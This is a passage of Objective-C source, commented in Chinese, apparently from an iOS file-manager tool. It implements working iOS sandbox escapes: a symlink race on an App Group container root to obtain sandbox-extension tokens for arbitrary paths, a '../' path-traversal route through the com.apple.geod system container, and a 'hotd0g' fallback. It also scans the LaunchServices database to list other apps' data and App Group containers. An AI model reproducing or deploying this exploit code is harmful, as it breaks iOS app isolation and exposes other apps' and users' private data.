            if (!inside.count) {
                rmdir(container.fileSystemRepresentation);
                rename(backup.fileSystemRepresentation, container.fileSystemRepresentation);
            }
        } else {
            unlink(backup.fileSystemRepresentation);
        }
    }

    gRaceGroup = group;
    for (int attempt = 0; attempt < 120; attempt++) {
        if (lstat(container.fileSystemRepresentation, &st) != 0 || !S_ISDIR(st.st_mode)) {
            gLastError = @"竞态中止：App Group 容器根不是真目录";
            return -8;
        }
        // 容器里的 Library/Caches 必须是真目录，否则会影响其它逻辑
        NSString *library = [container stringByAppendingPathComponent:@"Library"];
        NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
        mkdir(library.fileSystemRepresentation, 0755);
        if (lstat(caches.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode))
            unlink(caches.fileSystemRepresentation);
        if (lstat(caches.fileSystemRepresentation, &st) != 0)
            mkdir(caches.fileSystemRepresentation, 0755);

        NSString *symbolic = [parent stringByAppendingPathComponent:
                              [NSString stringWithFormat:@".mt_sw_%d_%d", getpid(), attempt]];
        if (lstat(symbolic.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode))
            unlink(symbolic.fileSystemRepresentation);
        if (symlink(grant.fileSystemRepresentation, symbolic.fileSystemRepresentation) != 0) {
            gLastError = [NSString stringWithFormat:@"竞态中止：建软链失败 errno=%d", errno];
            break;
        }

        int delay = attempt * 2 + (int)arc4random_uniform(2);
        gRaceGo = 0;
        gRaceStart = 0;
        if (gRaceToken) { free(gRaceToken); gRaceToken = NULL; }

        pthread_t thread;
        if (pthread_create(&thread, NULL, MTWQRaceThread, NULL) != 0) {
            gLastError = @"竞态中止：线程创建失败";
            unlink(symbolic.fileSystemRepresentation);
            break;
        }
        while (!gRaceGo) usleep(20);
        double deadline = gRaceStart + (double)delay;
        while (MTWQNowUs() < deadline) {}

        errno = 0;
        int moved = rename(container.fileSystemRepresentation, backup.fileSystemRepresentation);
        int movedErr = errno;
        int linked = -1;
        if (moved == 0) {
            errno = 0;
            linked = rename(symbolic.fileSystemRepresentation, container.fileSystemRepresentation);
        }
        pthread_join(thread, NULL);

        // 先把容器根恢复，再做别的
        BOOL cleaned = YES;
        if (moved == 0) {
            if (lstat(container.fileSystemRepresentation, &st) == 0) {
                if (S_ISLNK(st.st_mode)) {
                    if (unlink(container.fileSystemRepresentation) != 0) cleaned = NO;
                } else {
                    gLastError = @"竞态中止：容器根被别的对象占住，拒绝删除";
                    cleaned = NO;
                }
            }
            if (lstat(symbolic.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode))
                unlink(symbolic.fileSystemRepresentation);
            if (rename(backup.fileSystemRepresentation, container.fileSystemRepresentation) != 0)
                cleaned = NO;
        } else {
            unlink(symbolic.fileSystemRepresentation);
            gLastError = [NSString stringWithFormat:@"竞态失败：容器改名被拒 errno=%d", movedErr];
        }
        if (!cleaned) return -9;

        if (linked == 0 && gRaceToken) {
            int64_t handle = api->consume(gRaceToken);
            free(gRaceToken);
            gRaceToken = NULL;
            if (handle >= 0 && access(grant.fileSystemRepresentation, R_OK) == 0) {
                gLastError = nil;
                return handle;
            }
            if (handle >= 0 && api->release) api->release(handle);
        }
    }
    if (gRaceToken) { free(gRaceToken); gRaceToken = NULL; }
    if (!gLastError.length) gLastError = @"竞态路线 120 次都没拿到 token（系统可能已修）";
    return -9;
}


#pragma mark - geod 路线（class 12 + partDomain 相对穿越，不需要 App Group）

// Geod-MCM-PoC（0xjohnny）的思路：class 12 的 com.apple.geod 系统数据容器，
// part 3 的基路径是 com.apple.geod/Library/Caches，用 partDomain 的 "../" 就能
// 一路穿出到 /private/var，再往下想访问哪个目录就填哪个。
#define MTWQ_GEOD_SLOTS 32
static void *gGeodObjects[MTWQ_GEOD_SLOTS];
static char gGeodLastPath[1024];
static BOOL gGeodWorksChecked = NO;
static BOOL gGeodWorks = NO;

BOOL MTWQGeodReady(void) {
    MTWQAPI *api = MTWQLoad();
    return api && api->set_ids && api->set_part_domain && api->obj_copy &&
           api->obj_free && api->obj_activate;
}

// 只跑一次的实测探针：能激活 + 能 opendir 才算可用（签名/系统版本都会影响）
static BOOL MTWQGeodWorks(void) {
    if (gGeodWorksChecked) return gGeodWorks;
    gGeodWorksChecked = YES;
    if (!MTWQGeodReady()) return gGeodWorks = NO;
    int64_t h = MTWQGeodToken(@"/private/var/mobile/Library");
    if (h < 0) return gGeodWorks = NO;
    DIR *d = opendir("/private/var/mobile/Library");
    if (d) { closedir(d); gGeodWorks = YES; }
    else MTWQGeodRelease(h);
    return gGeodWorks;
}

int64_t MTWQGeodToken(NSString *target) {
    MTWQAPI *api = MTWQLoad();
    if (!api || !MTWQGeodReady()) return -2;
    struct stat st;
    if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;

    NSString *relative = nil;
    for (NSString *prefix in @[@"/private/var/", @"/var/"]) {
        if ([target hasPrefix:prefix]) { relative = [target substringFromIndex:prefix.length]; break; }
    }
    if (!relative.length) return -255;
    NSString *part = [@"../../../../../../" stringByAppendingString:relative];

    void *query = api->q_create();
    if (!query) return -3;
    api->set_class(query, 12);                       // 12 = 系统数据容器
    api->set_ids(query, xpc_string_create("com.apple.geod"));
    api->set_flags(query, kMTWQTokenFlagsIncludePath);
    api->set_part(query, 3);                         // 3 = Library/Caches
    api->set_part_domain(query, part.fileSystemRepresentation);

    void *borrowed = api->single(query);
    void *object = borrowed ? api->obj_copy(borrowed) : NULL;
    api->q_free(query);
    if (!object) { gLastError = @"geod 查询没有结果"; return -5; }

    const char *resolved = api->obj_path ? api->obj_path(object) : NULL;
    gGeodLastPath[0] = 0;
    if (resolved) strlcpy(gGeodLastPath, resolved, sizeof(gGeodLastPath));
    if (!api->obj_activate(object, false) && !api->obj_activate(object, true)) {
        api->obj_free(object);
        gLastError = @"geod 沙盒扩展激活失败";
        return -6;
    }
    for (int i = 0; i < MTWQ_GEOD_SLOTS; i++) {
        if (gGeodObjects[i] == NULL) {
            gGeodObjects[i] = object;                // 对象持有扩展，释放对象即撤销
            return MTWQ_GEOD_BASE + i;
        }
    }
    api->obj_free(object);
    gLastError = @"geod 句柄表已满";
    return -7;
}

NSString *MTWQGeodProbe(void) {
    static NSString *cached = nil;
    if (cached) return cached;
    if (!MTWQGeodReady()) { cached = @"geod：不可用（缺 container_object_* 符号）"; return cached; }
    NSArray<NSString *> *targets = @[ @"/private/var/mobile/Library",
                                      @"/private/var/mobile",
                                      @"/private/var/containers/Bundle/Application" ];
    NSString *last = nil;
    for (NSString *t in targets) {
        int64_t h = MTWQGeodToken(t);
        if (h < 0) {
            last = [NSString stringWithFormat:@"geod：可用但 %@ 授权失败（%lld %@）",
                    t, (long long)h, gLastError ?: @""];
            continue;
        }
        int n = 0;
        DIR *d = opendir(t.fileSystemRepresentation);
        if (d) {
            struct dirent *e;
            while ((e = readdir(d)) != NULL) if (e->d_name[0] != '.') n++;
            closedir(d);
        }
        cached = [NSString stringWithFormat:@"geod：可用（%@ 授权成功，readdir %d 项）", t, n];
        return cached;
    }
    cached = last ?: @"geod：可用（还没授权过路径）";
    return cached;
}

NSString *MTWQGeodSummary(void) {
    return MTWQGeodProbe();
}

static void MTWQGeodRelease(int64_t handle) {
    int slot = (int)(handle - MTWQ_GEOD_BASE);
    if (slot < 0 || slot >= MTWQ_GEOD_SLOTS) return;
    MTWQAPI *api = MTWQLoad();
    void *object = gGeodObjects[slot];
    gGeodObjects[slot] = NULL;
    if (object && api && api->obj_free) api->obj_free(object);
}


#pragma mark - 容器父目录（LaunchServices 合成列表 + csstore 扫描兜底）

// iOS 26/27 的 worse_query 拿不到「容器父目录」的 token（/var/mobile/Containers/Data/Application、
// Shared/AppGroup 这类），WQ Files 的做法是改从 LaunchServices 拿每个具体容器的路径。
// 这里先走 LSApplicationWorkspace 的私有接口；拿不到（老系统 / 接口被改）就退回直接
// 扫 lsd 的 csstore 数据库文件里的容器路径（WQFiles wq_ls_container_folders 的轻量版）。

// 只读一次 csstore，同时抽出 Data/Application、Data/PluginKitPlugin、Shared/AppGroup 三类容器路径。
static NSDictionary<NSString *, NSSet<NSString *> *> *MTWQLSStoreScan(void) {
    static NSDictionary<NSString *, NSSet<NSString *> *> *cached;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSMutableSet<NSString *> *apps = [NSMutableSet set];
        NSMutableSet<NSString *> *plugins = [NSMutableSet set];
        NSMutableSet<NSString *> *groups = [NSMutableSet set];
        cached = @{ @"app": apps, @"plugin": plugins, @"group": groups };

        NSString *caches = @"/private/var/mobile/Library/Caches";
        if (!MTWQGrant(caches)) return;
        NSArray<NSString *> *names = [NSFileManager.defaultManager contentsOfDirectoryAtPath:caches error:nil];
        NSString *best = nil;
        struct stat bestSt = {0};
        for (NSString *name in names ?: @[]) {
            if (![name hasPrefix:@"com.apple.LaunchServices-"] || ![name hasSuffix:@".csstore"]) continue;
            NSString *p = [caches stringByAppendingPathComponent:name];
            struct stat st;
            if (lstat(p.fileSystemRepresentation, &st) == 0 && (!best || st.st_mtimespec.tv_sec > bestSt.st_mtimespec.tv_sec)) {
                best = p; bestSt = st;
            }
        }
        if (!best.length || bestSt.st_size <= 0 || bestSt.st_size > (128 << 20)) return;

        int fd = open(best.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
        if (fd < 0) return;
        NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)bestSt.st_size];
        size_t done = 0;
        while (done < data.length) {
            ssize_t n = read(fd, (uint8_t *)data.mutableBytes + done, data.length - done);
            if (n < 0 && errno == EINTR) continue;
            if (n <= 0) break;
            done += (size_t)n;
        }
        close(fd);
        if (done < data.length) data.length = done;
        if (!data.length) return;

        const uint8_t *b = data.bytes;
        size_t n = data.length;
        NSString *__block prefixBase = @"";
        void (^scan)(const char *, NSMutableSet<NSString *> *) = ^(const char *needle, NSMutableSet<NSString *> *out) {
            size_t len = strlen(needle);
            const uint8_t *cursor = b, *end = b + n;
            while (cursor < end) {
                const uint8_t *hit = memmem(cursor, (size_t)(end - cursor), needle, len);
                if (!hit) break;
                cursor = hit + len;
                const char *u = (const char *)hit + len;
                char uuid[37];
                int ok = 1;
                for (int i = 0; i < 36; i++) {
                    char c = u[i];
                    BOOL hex = (c >= '0' && c <= '9') || (c >= 'A' && c <= 'F') || (c >= 'a' && c <= 'f');
                    BOOL dash = (c == '-') && (i == 8 || i == 13 || i == 18 || i == 23);
                    if (!hex && !dash) { ok = 0; break; }
                    uuid[i] = c;
                }
                if (!ok) continue;
                uuid[36] = 0;
                [out addObject:[NSString stringWithFormat:@"%@/%@", prefixBase, @(uuid)]];
            }
        };
        prefixBase = @"/private/var/mobile/Containers/Data/Application";
        scan("/private/var/mobile/Containers/Data/Application/", apps);
        scan("/var/mobile/Containers/Data/Application/", apps);
        prefixBase = @"/private/var/mobile/Containers/Data/PluginKitPlugin";
        scan("/private/var/mobile/Containers/Data/PluginKitPlugin/", plugins);
        scan("/var/mobile/Containers/Data/PluginKitPlugin/", plugins);
        prefixBase = @"/private/var/mobile/Containers/Shared/AppGroup";
        scan("/private/var/mobile/Containers/Shared/AppGroup/", groups);
        scan("/var/mobile/Containers/Shared/AppGroup/", groups);
    });
    return cached;
}

NSArray<NSString *> *MTWQContainerChildren(NSString *dir) {
    if (!dir.length) return nil;
    NSString *key = MTWQCanonical(dir);
    BOOL wantApp = [key isEqualToString:@"/private/var/mobile/Containers/Data/Application"];
    BOOL wantPlugin = [key isEqualToString:@"/private/var/mobile/Containers/Data/PluginKitPlugin"];
    BOOL wantGroup = [key isEqualToString:@"/private/var/mobile/Containers/Shared/AppGroup"];
    BOOL wantContainers = [key isEqualToString:@"/private/var/mobile/Containers"];
    BOOL wantHome = [key isEqualToString:@"/private/var/mobile"];
    if (!wantApp && !wantPlugin && !wantGroup && !wantContainers && !wantHome) return nil;

    if (wantHome) {
        // /var/mobile 本身在 iOS 26/27 也常常授权不到；WQ Files 也是把
        // Containers / Media / Library 作为入口单独列出
        return @[ [key stringByAppendingPathComponent:@"Containers"],
                  [key stringByAppendingPathComponent:@"Media"],
                  [key stringByAppendingPathComponent:@"Library"] ];
    }
    if (wantContainers) {
        // 只是目录名，够导航用；能不能进由下一层自己的授权决定
        return @[ [key stringByAppendingPathComponent:@"Data"],
                  [key stringByAppendingPathComponent:@"Bundle"],
                  [key stringByAppendingPathComponent:@"Shared"] ];
    }

    NSMutableOrderedSet<NSString *> *out = [NSMutableOrderedSet orderedSet];
    Class wsCls = NSClassFromString(@"LSApplicationWorkspace");
    id ws = [wsCls respondsToSelector:@selector(defaultWorkspace)] ? [(id)wsCls performSelector:@selector(defaultWorkspace)] : nil;
    NSArray *apps = [ws respondsToSelector:@selector(allInstalledApplications)] ? [ws performSelector:@selector(allInstalledApplications)] : nil;
    if (![apps isKindOfClass:NSArray.class]) apps = @[];

    SEL dataSel = NSSelectorFromString(@"dataContainerURL");
    SEL pluginsSel = NSSelectorFromString(@"plugInKitPlugins");
    SEL groupsSel = NSSelectorFromString(@"groupContainerURLs");
    void (^addURL)(id) = ^(id url) {
        if (![url isKindOfClass:NSURL.class]) return;
        NSString *p = MTWQCanonical([(NSURL *)url path]);
        if (!p.length) return;
        if ([p.stringByDeletingLastPathComponent isEqualToString:key]) [out addObject:p];
    };
    @try {
        for (id app in apps) {
            if (wantGroup) {
                if ([app respondsToSelector:groupsSel]) {
                    id dict = ((id (*)(id, SEL))objc_msgSend)(app, groupsSel);
                    if ([dict isKindOfClass:NSDictionary.class]) {
                        for (id k in (NSDictionary *)dict) addURL(((NSDictionary *)dict)[k]);
                    }
                }
            } else {
                if ([app respondsToSelector:dataSel]) addURL(((id (*)(id, SEL))objc_msgSend)(app, dataSel));
                if (wantPlugin && [app respondsToSelector:pluginsSel]) {
                    id plugins = ((id (*)(id, SEL))objc_msgSend)(app, pluginsSel);
                    if ([plugins isKindOfClass:NSArray.class]) {
                        for (id pl in (NSArray *)plugins)
                            if ([pl respondsToSelector:dataSel]) addURL(((id (*)(id, SEL))objc_msgSend)(pl, dataSel));
                    }
                }
            }
        }
    } @catch (NSException *ex) {
        // LS 私有方法异常：改用 csstore 扫描兜底
    }

    if (!out.count) {
        // LS 私有接口没给结果（groupContainerURLs 在部分版本不存在等）：扫 csstore
        NSDictionary<NSString *, NSSet<NSString *> *> *scan = MTWQLSStoreScan();
        NSSet<NSString *> *set = wantGroup ? scan[@"group"] : wantPlugin ? scan[@"plugin"] : scan[@"app"];
        for (NSString *p in set ?: @[]) [out addObject:p];
    }
    if (wantGroup && !out.count) {
        // 自己的 App Group 兜底（签名带 group 时一定能拿到）
        NSString *own = MTWQGroup();
        if (own.length) {
            NSString *p = MTWQGroupRoot(own);
            if (p.length && [p.stringByDeletingLastPathComponent isEqualToString:key]) [out addObject:p];
        }
    }
    if (!out.count) return nil;
    return [out.array sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [a compare:b];
    }];
}

#pragma mark - 对外

void MTWQGrantRoots(void) {
    if (!MTWQAvailable()) return;
    for (NSString *root in @[@"/var/containers/Bundle/Application",
                             @"/var/mobile/Containers/Data/Application",
                             @"/var/mobile/Containers/Shared/AppGroup",
                             @"/Applications"]) {
        MTWQGrant(root);
    }
    if (MTHotdAvailable()) MTHotdGrantRoots();
}


// 拿到 token 不等于真的能用：WQ Files 在 27.0.1 + AltStore App Group 上见过
// 「token 消费成功但目标仍然打不开」。只把沙盒拒绝（EPERM）当作没生效，
// EACCES 是普通 Unix 权限，token 改变不了。
static BOOL MTWQGrantOpens(NSString *path) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

static void MTWQReleaseToken(int64_t handle) {
    if (handle < 0) return;
    if (handle >= MTWQ_HOTDOG_HANDLE) return;                     // hotd0g：进程级，不可释放
    if (handle >= MTWQ_GEOD_BASE) { MTWQGeodRelease(handle); return; }
    MTWQAPI *api = MTWQLoad();
    if (api && api->release) api->release(handle);
}

// hotd0g 授权：成功后仍验证一次（Regitela/WQFiles 同款做法）
static int64_t MTWQHotdogHandle(NSString *key) {
    if (!MTHotdGrant(key)) return -1;
    return MTWQGrantOpens(key) ? MTWQ_HOTDOG_HANDLE : -1;
}

// 媒体目录的 hotd0g 优先带退避：换链期间系统清 Caches 会跟着清空链指向的媒体目录（WQFiles #147），
// 所以这些路径先试 hotd0g；失败后一分钟内不再为它重试，避免每个目录都拖慢一次。
static BOOL MTWQMediaWantsHotdog(NSString *canon, double now) {
    static double lastFailure = 0;
    NSString *p = canon;
    if (![p isEqualToString:@"/private/var/mobile"] && ![p isEqualToString:@"/private/var/mobile/Media"] &&
        ![p hasPrefix:@"/private/var/mobile/Media/"]) return NO;
    return !lastFailure || now - lastFailure >= 60;
}

static void MTWQMediaHotdogFailed(double now) {
    static double lastFailure;
    lastFailure = now;
}

// 单个路径的实际授权（持 acquire 锁调用；与 WQFiles wq_grant_acquire 对齐的自动选择）
static int64_t MTWQGrantAcquire(NSString *key, NSString *canon) {
    MTWQAccessRoute route = MTWQRoute();
    BOOL worsened = MTWQWorseQueryAvailable();
    BOOL geodOK = MTWQGeodWorks();
    BOOL hotdog = MTHotdAvailable();
    NSString *group = MTWQGroup();
    double now = MTWQNowUs() / 1e6;

    struct stat st;
    if (lstat(canon.fileSystemRepresentation, &st) != 0) {
        int e = errno;
        // hotd0g 不需要目标能被 stat：EPERM/EACCES 正是它要解决的路径
        if ((e == EPERM || e == EACCES) && hotdog) return MTWQHotdogHandle(canon);
        return -1;
    }

    BOOL library = [canon isEqualToString:@"/private/var/mobile/Library"] ||
                   [canon hasPrefix:@"/private/var/mobile/Library/"];
    BOOL media = hotdog && MTWQMediaWantsHotdog(canon, now);
    BOOL preferHotdog = route == MTWQAccessRoutePreferHotd0g ||
                        (route != MTWQAccessRouteWorseQueryOnly && (!worsened || media || library));
    BOOL hotdogFirst = hotdog && preferHotdog;

    int64_t handle = -1;
    BOOL triedHotdog = NO;

    // 1) hotd0g 优先的路径（mobile home 的 Library/Media、worse_query 被修、手动偏好）
    if (hotdogFirst) {
        handle = MTWQHotdogHandle(canon);
        triedHotdog = YES;
        if (media && handle < 0) MTWQMediaHotdogFailed(now);
    }

    // 2) geod：覆盖 /private/var 下路径；iOS 27 上 worse_query 的 token 接口常被拒，geod 更稳
    if (handle < 0 && geodOK && [canon hasPrefix:@"/private/var/"] &&
        route != MTWQAccessRouteWorseQueryOnly && route != MTWQAccessRoutePreferHotd0g) {
        int64_t g = MTWQGeodToken(canon);
        if (g >= 0) {
            if (MTWQGrantOpens(canon)) handle = g;
            else MTWQGeodRelease(g);
        }
    }

    // 3) worse_query（旧软链路线；27.3+ 的竞态路线放到第 5 步当最后手段）
    if (handle < 0 && worsened && !MTWQNeedsRace() &&
        route != MTWQAccessRoutePreferGeod && route != MTWQAccessRoutePreferHotd0g) {
        // 和 WQ Files 一样：两组 flags 都试；拿到 token 后再验证能不能真打开，
        // 能打开的那组记下来，以后优先用。iOS 26 需要 alt flags 优先。
        static int preferAlt = -1;
        BOOL altFirst = preferAlt >= 0 ? (BOOL)preferAlt
                                       : (NSProcessInfo.processInfo.operatingSystemVersion.majorVersion < 27);
        handle = MTWQLegacyTokenEx(group, canon, altFirst, NULL);
        if (handle >= 0 && !MTWQGrantOpens(canon)) { MTWQReleaseToken(handle); handle = -1; }
        if (handle < 0 && handle != -1 && handle != -2) {
            int64_t alt = MTWQLegacyTokenEx(group, canon, !altFirst, NULL);
            if (alt >= 0 && MTWQGrantOpens(canon)) { handle = alt; altFirst = !altFirst; }
            else if (alt >= 0) MTWQReleaseToken(alt);
        }
        if (handle >= 0 && preferAlt < 0) preferAlt = altFirst ? 1 : 0;
    }

    // 4) hotd0g 兜底：worse_query/geod 都失败时（iOS 27.3 被修后也是它接着顶）
    if (handle < 0 && hotdog && !triedHotdog && route != MTWQAccessRouteWorseQueryOnly) {
        static dispatch_once_t announced;
        dispatch_once(&announced, ^{ gLastError = @"worse_query/geod 都拒绝了这个路径，改走 hotd0g"; });
        handle = MTWQHotdogHandle(canon);
    }

    // 5) 27.3+ 容器根竞态：自动模式下 geod 与 hotd0g 都失败后的最后手段
    if (handle < 0 && route == MTWQAccessRouteAuto && MTWQNeedsRace() && group.length) {
        static dispatch_once_t announced;
        dispatch_once(&announced, ^{ gLastError = @"geod/hotd0g 都失败，尝试 27.3+ 容器根竞态"; });
        handle = MTWQRaceToken(group, canon);
        if (handle >= 0 && !MTWQGrantOpens(canon)) { MTWQReleaseToken(handle); handle = -1; }
    }
    return handle;
}

BOOL MTWQGrant(NSString *path) {
    if (!path.length) return NO;
    if (!MTWQAvailable()) return NO;

    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gGrants = [NSMutableDictionary new];
        gGrantOrder = [NSMutableArray new];
        gLock = [NSRecursiveLock new];
        gAcquireLock = [NSRecursiveLock new];
    });

    NSString *key = MTWQCanonical(path);
    NSString *canon = key;
    [gLock lock];
    if (gGrants[key]) {
        [gGrantOrder removeObject:key];
        [gGrantOrder addObject:key];
        [gLock unlock];
        return YES;
    }
    [gLock unlock];

    for (int attempt = 0; attempt < 2; attempt++) {
        [gAcquireLock lock];
        [gLock lock];
        if (gGrants[key]) {
            [gGrantOrder removeObject:key];
            [gGrantOrder addObject:key];
            [gLock unlock];
            [gAcquireLock unlock];
            return YES;
        }
        [gLock unlock];

        int64_t handle = MTWQGrantAcquire(key, canon);

        [gLock lock];
        if (handle >= 0) {
            while (gGrantOrder.count >= 128) {          // 内核限制进程持有的沙盒扩展数量
                NSString *oldest = gGrantOrder.firstObject;
                int64_t h = gGrants[oldest].longLongValue;
                MTWQReleaseToken(h);
                [gGrants removeObjectForKey:oldest];
                [gGrantOrder removeObjectAtIndex:0];
            }
            gGrants[key] = @(handle);
            [gGrantOrder addObject:key];
        }
        [gLock unlock];
        [gAcquireLock unlock];
        if (handle >= 0) return YES;
        if (handle == -1 || handle == -2) break;    // 结构性失败（目标不在可覆盖范围），不再重试
    }
    return NO;
}
